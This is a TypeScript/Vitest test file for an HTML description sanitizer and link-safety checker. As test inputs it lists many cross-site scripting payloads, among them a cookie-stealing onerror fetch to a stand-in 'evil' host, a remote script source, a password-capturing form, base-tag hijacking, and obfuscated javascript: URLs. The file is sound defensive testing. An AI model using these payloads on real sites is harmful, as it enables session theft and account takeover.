import { describe, expect, it } from 'vitest';
import { isSafeDescriptionLink, sanitizeDescriptionHtml } from './descriptionHtml';

describe('sanitizeDescriptionHtml', () => {
  it('keeps editor formatting and drops its attributes', () => {
    expect(sanitizeDescriptionHtml(
      '<p class="MsoNormal"><b>Park</b> at the <span style="color:red">lot</span>.</p>'
      + '<ul><li><em>One</em></li><li><strong>Two</strong><br/></li></ul><div>Walk <i>in</i>.<br></div>',
    )).toBe(
      '<p><b>Park</b> at the <span>lot</span>.</p>'
      + '<ul><li><em>One</em></li><li><strong>Two</strong><br></li></ul><div>Walk <i>in</i>.<br></div>',
    );
  });

  it('keeps http, https, and mailto links and nothing else on them', () => {
    expect(sanitizeDescriptionHtml(
      '<a href="https://example.com/a?b=1&amp;c=2" target="_blank" onclick="x()">site</a>',
    )).toBe('<a href="https://example.com/a?b=1&amp;c=2">site</a>');
    expect(sanitizeDescriptionHtml("<A HREF='http://example.com'>x</A>")).toBe(
      '<a href="http://example.com">x</a>',
    );
    expect(sanitizeDescriptionHtml('<a href=mailto:guide@example.com>mail</a>')).toBe(
      '<a href="mailto:guide@example.com">mail</a>',
    );
  });

  it('drops the opening tag of a link with an unsafe href', () => {
    for (const href of [
      'javascript:alert(1)',
      'java\tscript:alert(1)',
      ' javascript:alert(1)',
      'JaVaScRiPt:alert(1)',
      'data:text/html,<script>alert(1)</script>',
      'vbscript:msgbox(1)',
      '&#106;avascript:alert(1)',
      '//evil.example',
      '',
    ]) {
      expect(sanitizeDescriptionHtml(`<a href="${href}">x</a>`)).not.toContain('<a');
    }
    expect(sanitizeDescriptionHtml('<a>plain</a>')).toBe('plain</a>');
  });

  it('removes scripts, event handlers, and other active markup', () => {
    const attacks = [
      '<img src=x onerror="fetch(\'https://evil/\'+document.cookie)">',
      '<script>alert(1)</script>',
      '<SCRIPT SRC=//evil.example/x.js></SCRIPT>',
      '<svg onload=alert(1)><circle/></svg>',
      '<svg><script>alert(1)</script></svg>',
      '<math><mtext><style><img src=x onerror=alert(1)></style></mtext></math>',
      '<iframe src="javascript:alert(1)"></iframe>',
      '<style>@import "https://evil/x.css";</style>',
      '<body onload=alert(1)>',
      '<p onmouseover="alert(1)">hover</p>',
      '<b/onmouseover=alert(1)>bold</b>',
      '<scr<!-- -->ipt>alert(1)</script>',
      '<scr<script>x</script>ipt>alert(1)</script>',
      '<img src="x" title="a>b" onerror=alert(1)>',
      '<<img src=x onerror=alert(1)>',
      '<!--><img src=x onerror=alert(1)>-->',
      '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>',
      '<a href="https://ok" onclick="alert(1)">ok</a>',
      '<form action="https://evil"><input name=password></form>',
      '<object data="javascript:alert(1)"></object>',
      '<meta http-equiv="refresh" content="0;url=javascript:alert(1)">',
      '<base href="https://evil/">',
      '<a href="https://ok"style="x:expression(alert(1))">x</a>',
    ];
    for (const attack of attacks) {
      const clean = sanitizeDescriptionHtml(attack);
      const tags = clean.match(/<[^>]*>/g) ?? [];
      for (const tag of tags) {
        expect(tag, `${attack} → ${clean}`).toMatch(/^<\/?[a-z0-9]+>$|^<a href="(https?:\/\/|mailto:)[^"]*">$/);
      }
      expect(clean).not.toMatch(/<(script|img|svg|iframe|style|body|form|input|meta|base|object)/i);
    }
  });

  it('escapes every < that is not an allowed tag, so the browser sees it as text', () => {
    expect(sanitizeDescriptionHtml('Grade <6a and a < b')).toBe('Grade &lt;6a and a &lt; b');
    expect(sanitizeDescriptionHtml('<b <img src=x onerror=alert(1)>')).toBe('&lt;b ');
    expect(sanitizeDescriptionHtml('Keep &lt;tags&gt; &amp; text')).toBe('Keep &lt;tags&gt; &amp; text');
  });

  it('keeps the text of unknown tags and drops the contents of scripts and styles', () => {
    expect(sanitizeDescriptionHtml('<font color="red">Red</font> <o:p>Word</o:p>')).toBe('Red Word');
    expect(sanitizeDescriptionHtml('<!--[if gte mso 9]><xml>w</xml><![endif]-->A<style>p{}</style>B')).toBe('AB');
    expect(sanitizeDescriptionHtml('<!doctype html><?xml version="1.0"?>Text')).toBe('Text');
  });

  it('gives the same result when run twice', () => {
    for (const input of [
      '<p><b>Park</b> <a href="https://x.example/?a=1&amp;b=2">here</a></p>',
      'a < b <img src=x onerror=alert(1)> <scr<!-- -->ipt>x</script>',
      '<a href="https://ok" onclick="x">ok</a><br/></br>',
    ]) {
      const once = sanitizeDescriptionHtml(input);
      expect(sanitizeDescriptionHtml(once)).toBe(once);
    }
  });
});

describe('isSafeDescriptionLink', () => {
  it('accepts http, https, and mailto URLs only', () => {
    expect(isSafeDescriptionLink('https://example.com/path?q=1')).toBe(true);
    expect(isSafeDescriptionLink('HTTP://example.com')).toBe(true);
    expect(isSafeDescriptionLink('mailto:guide@example.com')).toBe(true);
    expect(isSafeDescriptionLink('javascript:alert(1)')).toBe(false);
    expect(isSafeDescriptionLink('java\tscript:alert(1)')).toBe(false);
    expect(isSafeDescriptionLink('https://example.com/"onclick="x')).toBe(false);
    expect(isSafeDescriptionLink('https://example.com/ a')).toBe(false);
    expect(isSafeDescriptionLink('ftp://example.com')).toBe(false);
  });
});
